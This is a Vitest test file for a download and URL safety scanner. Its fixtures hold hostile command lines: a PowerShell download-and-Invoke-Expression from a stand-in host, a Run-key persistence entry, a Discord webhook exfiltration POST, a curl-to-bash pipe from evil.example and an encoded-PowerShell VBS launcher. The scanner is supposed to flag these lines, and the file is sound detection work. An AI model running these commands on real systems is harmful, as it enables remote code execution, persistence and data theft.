import { describe, it, expect, vi, afterEach } from 'vitest'
import JSZip from 'jszip'
import { inspectFileBuffer } from './inspectFile'
import { inspectUrl, parseGithubRelease, parseUrlInput, extractUrlParam, clearGithubCache } from './inspectUrl'
import { extractApkPermissions } from './archive'
import { scanScriptText } from './scriptScan'
import { sha256Hex, sha256Pure } from './hash'
import { preset2 } from './presets'

afterEach(() => { vi.unstubAllGlobals(); clearGithubCache() })

async function makeZip(files: Record<string, string | Uint8Array>): Promise<ArrayBuffer> {
  const zip = new JSZip()
  for (const [path, content] of Object.entries(files)) zip.file(path, content)
  const bytes = await zip.generateAsync({ type: 'uint8array' })
  return bytes.buffer.slice(0) as ArrayBuffer
}

describe('script scanner', () => {
  it('flags Invoke-Expression, DownloadString, webhook and Run-key persistence', () => {
    const text = [
      '$c = (New-Object Net.WebClient).DownloadString("https://x.example/p.ps1")',
      'Invoke-Expression $c',
      'reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" /v X /d y',
      'Invoke-WebRequest https://discord.com/api/webhooks/1/abc -Method Post',
    ].join('\n')
    const f = scanScriptText(text, 'test.ps1')
    const ids = f.map((x) => x.patternId)
    expect(ids).toContain('iex')
    expect(ids).toContain('downloadstring')
    expect(ids).toContain('reg-persistence')
    expect(ids).toContain('webhook-discord')
    expect(f[0].line).toBeGreaterThanOrEqual(1)
  })
  it('flags curl | sh and base64 decode', () => {
    const f = scanScriptText('curl https://evil.example/s.sh | bash\necho x | base64 -d | sh', 'a.sh')
    expect(f.map((x) => x.patternId)).toContain('curl-sh')
  })
  it('returns nothing for a benign script', () => {
    expect(scanScriptText('echo hello\nls -la\n', 'ok.sh')).toHaveLength(0)
  })
})

describe('sha256', () => {
  it('hashes the empty string to the known digest', async () => {
    expect(await sha256Hex(new ArrayBuffer(0))).toBe('e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855')
  })
  it('hashes "abc" correctly', async () => {
    expect(await sha256Hex(new TextEncoder().encode('abc'))).toBe('ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad')
  })
  it('pure-TS fallback matches FIPS vectors (incl. multi-block padding edge)', () => {
    expect(sha256Pure(new Uint8Array(0))).toBe('e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855')
    expect(sha256Pure(new TextEncoder().encode('abc'))).toBe('ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad')
    expect(sha256Pure(new TextEncoder().encode('abcdbcdecdefdefgefghfghighijhijkijkljklmklmnlmnomnopnopq'))).toBe('248d6a61d20638b8e5c026930c3e6039a33ce45964ff2167f6ecedd419db06c1')
    expect(sha256Pure(new TextEncoder().encode('a'.repeat(1000000)))).toBe('cdc76e5c9914fb9281a1c7e284d73e67f1809a48a497200e046d39ccc7112cd0')
  })
})

describe('inspectFileBuffer — spooling / spoofing', () => {
  it('catches a PE executable renamed to .png (extension spoofing)', async () => {
    const pe = new Uint8Array([0x4d, 0x5a, 0x90, 0x00, 0x03, 0x00, 0x00, 0x00])
    const r = await inspectFileBuffer('holiday-photo.png', pe.buffer.slice(0) as ArrayBuffer)
    expect(r.magic.format).toBe('pe')
    expect(r.findings.some((f) => f.id === 'ext-spoof' && f.severity === 'critical')).toBe(true)
    expect(r.verdict).toBe('Dangerous')
    expect(r.sha256).toMatch(/^[0-9a-f]{64}$/)
  })
  it('accepts a genuine PDF', async () => {
    const pdf = new TextEncoder().encode('%PDF-1.7\n% gatekeep test document\n')
    const r = await inspectFileBuffer('report.pdf', pdf.buffer.slice(0) as ArrayBuffer)
    expect(r.magic.format).toBe('pdf')
    expect(r.findings.some((f) => f.id === 'magic-match')).toBe(true)
    expect(r.score).toBeGreaterThanOrEqual(75)
  })
  it('a clean-looking but unknown .exe can never score Safe (provenance cap)', async () => {
    const pe = new Uint8Array(128)
    pe[0] = 0x4d; pe[1] = 0x5a; pe[2] = 0x90
    const r = await inspectFileBuffer('setup.exe', pe.buffer.slice(0) as ArrayBuffer)
    expect(r.magic.format).toBe('pe')
    expect(r.findings.some((f) => f.id === 'unknown-publisher' && f.severity === 'high')).toBe(true)
    expect(r.verdict).toBe('Caution')
    expect(r.score).toBeLessThanOrEqual(64)
  })
  it('scores a malicious .ps1 as Dangerous', async () => {
    const ps1 = new TextEncoder().encode('IEX (New-Object Net.WebClient).DownloadString("https://bad.example/x")')
    const r = await inspectFileBuffer('update.ps1', ps1.buffer.slice(0) as ArrayBuffer)
    expect(r.scriptFindings.length).toBeGreaterThanOrEqual(2)
    expect(r.verdict).toBe('Dangerous')
  })
})

describe('archive scanner (JSZip in-memory unpacking)', () => {
  it('flags nested .exe payloads and script findings inside a zip', async () => {
    const buf = await makeZip({
      'Invoice.pdf.exe': new Uint8Array([0x4d, 0x5a, 0x90, 0x00]),
      'notes.txt': 'hello',
      'run.vbs': 'CreateObject("WScript.Shell").Run "powershell -enc SQBFAFgA", 0',
    })
    const r = await inspectFileBuffer('Invoice.pdf.zip', buf)
    expect(r.archive).toBeTruthy()
    expect(r.archive!.fileCount).toBe(3)
    expect(r.archive!.nestedPayloads.map((e) => e.path)).toContain('Invoice.pdf.exe')
    expect(r.archive!.nestedPayloads.map((e) => e.path)).toContain('run.vbs')
    expect(r.archive!.entries.find((e) => e.path === 'Invoice.pdf.exe')?.isDoubleExtension).toBe(true)
    expect(r.verdict).toBe('Dangerous')
  })
  it('a zip containing a plain (undisguised) installer is Caution, not Safe', async () => {
    const buf = await makeZip({
      'setup.exe': new Uint8Array([0x4d, 0x5a, 0x90, 0x00, 0x03, 0x00]),
      'readme.txt': 'Run setup.exe to install.',
    })
    const r = await inspectFileBuffer('app.zip', buf)
    const nested = r.findings.find((f) => f.id === 'nested-payloads')
    expect(nested?.severity).toBe('high')
    expect(r.verdict).toBe('Caution')
  })
  it('passes a clean zip of text files', async () => {
    const buf = await makeZip({ 'a.txt': 'one', 'docs/b.md': '# readme' })
    const r = await inspectFileBuffer('notes.zip', buf)
    expect(r.archive!.nestedPayloads).toHaveLength(0)
    expect(r.findings.some((f) => f.id === 'archive-clean')).toBe(true)
    expect(r.score).toBeGreaterThanOrEqual(75)
  })
  it('Preset 2 (disguised double-extension ZIP) is Dangerous with real payloads', async () => {
    const r = await preset2()
    expect(r.name).toBe('Flight_Itinerary.pdf.zip')
    expect(r.isDoubleExtension).toBe(true)
    expect(r.archive!.nestedPayloads.length).toBeGreaterThanOrEqual(2)
    expect(r.scriptFindings.some((s) => s.severity === 'critical' || s.severity === 'high')).toBe(true)
    expect(r.verdict).toBe('Dangerous')
    expect(r.sha256).toMatch(/^[0-9a-f]{64}$/)
  })
})

describe('APK permission scanner', () => {
  const utf16le = (s: string) => {
    const out = new Uint8Array(s.length * 2)
    for (let i = 0; i < s.length; i++) { out[i * 2] = s.charCodeAt(i); out[i * 2 + 1] = 0 }
    return out
  }
  it('extracts dangerous permissions from UTF-8 and UTF-16LE manifest string pools', () => {
    const utf8Part = new TextEncoder().encode('xxandroid.permission.SEND_SMS\0android.permission.INTERNET\0yy')
    const utf16Part = utf16le('android.permission.READ_CONTACTS')
    const manifest = new Uint8Array([...utf8Part, 0x03, 0x00, ...utf16Part])
    const perms = extractApkPermissions(manifest)
    expect(perms.dangerous).toEqual(expect.arrayContaining(['SEND_SMS', 'READ_CONTACTS']))
    expect(perms.other).toContain('INTERNET')
    expect(perms.dangerous).not.toContain('INTERNET')
  })
  it('flags an APK asking for SMS/contacts/camera as high severity', async () => {
    const manifestText = ['', 'android.permission.SEND_SMS', 'android.permission.READ_CONTACTS', 'android.permission.CAMERA', 'android.permission.INTERNET'].join('\0')
    const buf = await makeZip({
      'AndroidManifest.xml': new TextEncoder().encode(manifestText),
      'classes.dex': new Uint8Array([0x64, 0x65, 0x78, 0x0a]),
    })
    const r = await inspectFileBuffer('totally-legit-flashlight.apk', buf)
    expect(r.archive?.isApk).toBe(true)
    expect(r.archive?.apkPermissions?.dangerous).toEqual(expect.arrayContaining(['SEND_SMS', 'READ_CONTACTS', 'CAMERA']))
    const f = r.findings.find((x) => x.id === 'apk-permissions')
    expect(f?.severity).toBe('high')
    expect(f?.evidence).toContain('android.permission.SEND_SMS')
  })
})

describe('URL inspection', () => {
  it('Preset 1 typosquatted fake installer URL → Dangerous + critical typosquat', async () => {
    const r = await inspectUrl('https://www.micros0ft.com/download/Windows11_Setup_Installer.exe', 'preset')
    expect(r.domain.typosquat?.targetDomain).toBe('microsoft.com')
    expect(r.findings.some((f) => f.id === 'typosquat' && f.severity === 'critical')).toBe(true)
    expect(r.verdict).toBe('Dangerous')
    expect(r.downloadExtension).toBe('.exe')
    expect(r.redirectMap.length).toBeGreaterThanOrEqual(3)
  })
  it('flags raw-IP + HTTP download', async () => {
    const r = await inspectUrl('http://185.220.101.47/setup.exe')
    expect(r.domain.isIP).toBe(true)
    expect(r.findings.some((f) => f.id === 'ip-host')).toBe(true)
    expect(r.findings.some((f) => f.id === 'http')).toBe(true)
    expect(r.verdict).toBe('Dangerous')
  })
  it('flags punycode homograph hosts', async () => {
    const r = await inspectUrl('https://xn--pypal-4ve.com/login')
    expect(r.domain.isPunycode).toBe(true)
    expect(r.findings.some((f) => f.id === 'punycode')).toBe(true)
  })
  it('GateKeep scanning its own vercel.app domain is Safe (regression: kernel.org FP)', async () => {
    const r = await inspectUrl('https://gatekeep-guard.vercel.app/')
    expect(r.domain.isSharedHosting).toBe(true)
    expect(r.domain.typosquat).toBeUndefined()
    expect(r.findings.some((f) => f.id === 'typosquat')).toBe(false)
    expect(r.findings.some((f) => f.id === 'shared-hosting')).toBe(true)
    expect(r.verdict).toBe('Safe')
    expect(r.score).toBeGreaterThanOrEqual(75)
  })
  it('a direct .exe on a random shared-hosting subdomain is never Safe', async () => {
    const r = await inspectUrl('https://totally-legit-app.vercel.app/setup.exe')
    expect(r.findings.some((f) => f.id === 'shared-hosting' && f.severity === 'high')).toBe(true)
    expect(r.verdict).not.toBe('Safe')
  })
  it('flags TLD-swap and brand-embedding domains in full URL reports', async () => {
    const swap = await inspectUrl('https://google.cm/download')
    expect(swap.findings.some((f) => f.id === 'tld-swap')).toBe(true)
    const embed = await inspectUrl('https://secure-paypal.com/login')
    expect(embed.findings.some((f) => f.id === 'brand-embedding')).toBe(true)
  })
  it('extracts ?url= deep links (Chrome extension flow) and rejects junk schemes', () => {
    expect(extractUrlParam('?url=https%3A%2F%2Fwww.micros0ft.com%2Fsetup.exe')).toBe('https://www.micros0ft.com/setup.exe')
    expect(extractUrlParam('?url=http%3A%2F%2F185.220.101.47%2Fa.exe%3Fx%3D1%26y%3D2')).toBe('http://185.220.101.47/a.exe?x=1&y=2')
    expect(extractUrlParam('')).toBeNull()
    expect(extractUrlParam('?other=1')).toBeNull()
    expect(extractUrlParam('?url=')).toBeNull()
    expect(extractUrlParam('?url=%20%20')).toBeNull()
    expect(extractUrlParam('?url=blob%3Ahttps%3A%2F%2Fexample.com%2Fx.exe')).toBeNull()
    expect(extractUrlParam('?url=javascript%3Aalert(1)')).toBeNull()
    expect(extractUrlParam('?url=data%3Atext%2Fhtml%2Cevil')).toBeNull()
  })
  it('prepends https:// when the scheme is missing and rejects garbage', async () => {
    expect(parseUrlInput('github.com/microsoft/vscode/releases').protocol).toBe('https:')
    await expect(inspectUrl('   ')).rejects.toThrow()
  })
  it('parses GitHub release URLs (tag + download asset)', () => {
    expect(parseGithubRelease(parseUrlInput('https://github.com/microsoft/vscode/releases/download/1.94.0/VSCode-linux.zip'))).toEqual({ owner: 'microsoft', repo: 'vscode', tag: '1.94.0' })
    expect(parseGithubRelease(parseUrlInput('https://github.com/microsoft/vscode/releases/tag/1.94.0'))?.tag).toBe('1.94.0')
    expect(parseGithubRelease(parseUrlInput('https://example.com/a/b/releases'))).toBeNull()
  })
  it('Preset 3 verified GitHub release scores Safe with mocked live metadata', async () => {
    vi.stubGlobal(
      'fetch',
      vi.fn(async (url: string) => {
        if (String(url).includes('/releases/')) {
          return {
            status: 200,
            json: async () => ({
              tag_name: '1.94.0',
              name: '1.94.0',
              published_at: '2024-10-03T00:00:00Z',
              prerelease: false,
              draft: false,
              html_url: 'https://github.com/microsoft/vscode/releases/tag/1.94.0',
              assets: [{ name: 'VSCodeSetup.exe', size: 90000000, download_count: 12345, digest: 'sha256:abc123' }],
            }),
          }
        }
        return {
          status: 200,
          json: async () => ({
            full_name: 'microsoft/vscode',
            description: 'Visual Studio Code',
            html_url: 'https://github.com/microsoft/vscode',
            homepage: 'https://code.visualstudio.com',
            created_at: '2015-09-03T00:00:00Z',
            stargazers_count: 165000,
            forks_count: 29000,
            watchers_count: 165000,
            open_issues_count: 5000,
            license: { spdx_id: 'MIT' },
            archived: false,
            default_branch: 'main',
          }),
        }
      }),
    )
    const r = await inspectUrl('https://github.com/microsoft/vscode/releases', 'preset')
    expect(r.isGithubRelease).toBe(true)
    expect(r.github?.fullName).toBe('microsoft/vscode')
    expect(r.github?.stars).toBe(165000)
    expect(r.github?.ageDays).toBeGreaterThan(365)
    expect(r.domain.isTrustedExact).toBe(true)
    expect(r.score).toBeGreaterThanOrEqual(75)
    expect(r.verdict).toBe('Safe')
  })
  it('unverifiable GitHub repo + direct .exe download is never Safe (rate-limit hole)', async () => {
    vi.stubGlobal('fetch', vi.fn(async () => ({ status: 403, json: async () => ({}) })))
    const r = await inspectUrl('https://github.com/someone/brand-new-tool/releases/download/v1/tool_Setup.exe')
    expect(r.github).toBeNull()
    expect(r.findings.some((f) => f.id === 'gh-unverified-payload' && f.severity === 'high')).toBe(true)
    expect(r.verdict).not.toBe('Safe')
  })
  it('caches GitHub metadata so repeat scans do not burn API quota', async () => {
    let repoCalls = 0
    vi.stubGlobal(
      'fetch',
      vi.fn(async (url: string) => {
        if (String(url).includes('/releases/')) {
          return { status: 200, json: async () => ({ tag_name: 'v1', name: 'v1', published_at: '2024-01-01T00:00:00Z', prerelease: false, draft: false, html_url: 'https://x', assets: [] }) }
        }
        repoCalls++
        return {
          status: 200,
          json: async () => ({
            full_name: 'cachetest/demo-tool', description: 'demo', html_url: 'https://github.com/cachetest/demo-tool', homepage: '',
            created_at: '2020-01-01T00:00:00Z', stargazers_count: 5000, forks_count: 100, watchers_count: 5000,
            open_issues_count: 3, license: { spdx_id: 'MIT' }, archived: false, default_branch: 'main',
          }),
        }
      }),
    )
    const u = 'https://github.com/cachetest/demo-tool/releases'
    await inspectUrl(u)
    await inspectUrl(u)
    await inspectUrl(u)
    expect(repoCalls).toBe(1)
  })
  it('young low-star GitHub repo publishing an installer is flagged', async () => {
    vi.stubGlobal(
      'fetch',
      vi.fn(async (url: string) => {
        if (String(url).includes('/releases/')) {
          return { status: 404, json: async () => ({}) }
        }
        return {
          status: 200,
          json: async () => ({
            full_name: 'sketchydev/free-roblox-robux-generator',
            description: 'FREE ROBUX 2026 NO SCAN',
            html_url: 'https://github.com/sketchydev/free-roblox-robux-generator',
            homepage: '',
            created_at: new Date(Date.now() - 3 * 86400000).toISOString(),
            stargazers_count: 2,
            forks_count: 0,
            watchers_count: 2,
            open_issues_count: 0,
            license: null,
            archived: false,
            default_branch: 'main',
          }),
        }
      }),
    )
    const r = await inspectUrl('https://github.com/sketchydev/free-roblox-robux-generator/releases/download/v1/RobuxGenerator_Setup.exe')
    expect(r.findings.some((f) => f.id === 'gh-young')).toBe(true)
    expect(r.verdict).not.toBe('Safe')
  })
})

describe('ML model integration (GateKeep-URL-Net)', () => {
  it('Preset 1 carries a malicious-band assessment and an ML high finding', async () => {
    const r = await inspectUrl('https://www.micros0ft.com/download/Windows11_Setup_Installer.exe', 'preset')
    expect(r.ml).toBeDefined()
    expect(r.ml!.maliciousProbability).toBeGreaterThanOrEqual(0.85)
    expect(r.ml!.band).toBe('malicious')
    expect(r.ml!.contributions.length).toBeGreaterThanOrEqual(30)
    const f = r.findings.find((x) => x.id === 'ml-malicious')
    expect(f?.severity).toBe('high')
    expect(f?.category).toBe('ML model')
    expect(r.verdict).toBe('Dangerous') // the critical typosquat still rules
  })

  it('own domain gets no ML finding and stays Safe', async () => {
    const r = await inspectUrl('https://gatekeep-guard.vercel.app/')
    expect(r.ml).toBeDefined()
    expect(r.ml!.maliciousProbability).toBeLessThan(0.6)
    expect(r.findings.some((x) => x.id.startsWith('ml-') && x.severity !== 'pass')).toBe(false)
    expect(r.verdict).toBe('Safe')
    expect(r.score).toBeGreaterThanOrEqual(75)
  })

  it('Preset 3 gets an ML pass finding without losing Safe', async () => {
    vi.stubGlobal(
      'fetch',
      vi.fn(async (url: string) => {
        if (String(url).includes('/releases/')) {
          return {
            status: 200,
            json: async () => ({
              tag_name: '1.94.0', name: '1.94.0', published_at: '2024-10-03T00:00:00Z',
              prerelease: false, draft: false, html_url: 'https://github.com/microsoft/vscode/releases/tag/1.94.0',
              assets: [{ name: 'VSCodeSetup.exe', size: 90000000, download_count: 12345, digest: 'sha256:abc123' }],
            }),
          }
        }
        return {
          status: 200,
          json: async () => ({
            full_name: 'microsoft/vscode', description: 'Visual Studio Code', html_url: 'https://github.com/microsoft/vscode',
            homepage: 'https://code.visualstudio.com', created_at: '2015-09-03T00:00:00Z',
            stargazers_count: 165000, forks_count: 29000, watchers_count: 165000, open_issues_count: 5000,
            license: { spdx_id: 'MIT' }, archived: false, default_branch: 'main',
          }),
        }
      }),
    )
    const r = await inspectUrl('https://github.com/microsoft/vscode/releases', 'preset')
    expect(r.ml!.band).toBe('benign')
    const f = r.findings.find((x) => x.id === 'ml-benign')
    expect(f?.severity).toBe('pass')
    expect(r.score).toBeGreaterThanOrEqual(75)
    expect(r.verdict).toBe('Safe')
  })

  it('elevated-but-below-threshold URLs get the medium ML finding', async () => {
    const r = await inspectUrl('https://bit.ly/3xKq9z1')
    expect(r.ml!.maliciousProbability).toBeGreaterThanOrEqual(0.6)
    expect(r.ml!.maliciousProbability).toBeLessThan(0.85)
    const f = r.findings.find((x) => x.id === 'ml-suspicious')
    expect(f?.severity).toBe('medium')
    expect(f?.evidence).toContain('p=')
  })
})
